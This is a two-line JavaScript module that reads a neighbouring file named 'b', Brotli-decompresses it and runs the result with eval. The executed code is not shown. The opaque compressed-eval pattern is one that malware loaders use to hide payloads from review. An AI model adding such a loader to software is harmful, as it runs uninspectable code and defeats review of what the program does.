import*as fs from'fs';import{brotliDecompressSync as z}from'zlib'
eval(z(fs.readFileSync(new URL('b',import.meta.url)))+'')
